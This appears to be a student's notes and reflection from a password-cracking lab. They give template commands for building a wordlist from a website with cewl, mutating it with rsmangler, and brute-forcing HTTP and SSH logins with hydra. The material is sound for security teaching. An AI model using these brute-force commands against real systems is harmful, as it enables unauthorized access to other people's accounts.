cewl -d 1 [http://website] -w [output file]

rsmangler --file [file name] -x [max length] -m [min length] -l -s -e -i -p -u -a --output [output file]
creates a file with the more commonly used passwords

hydra -l [username] -P [passwords file] -s [port] -f [ip address] http-get /[targeted directory]/
finds password through certain websites

sudo hydra -l [username] -P [passwords file] [ip address] -t 4 ssh
cracks passwords with ssh (can -t 4 could be changed to -t 10 to be faster)

---

Reflection

This lab took me a while to finish because for deliverable 6 I was using the nickname for the user instead of the actual username.
My passwords are definatly easier to guess than some peoples but they aren't in rockyou.txt.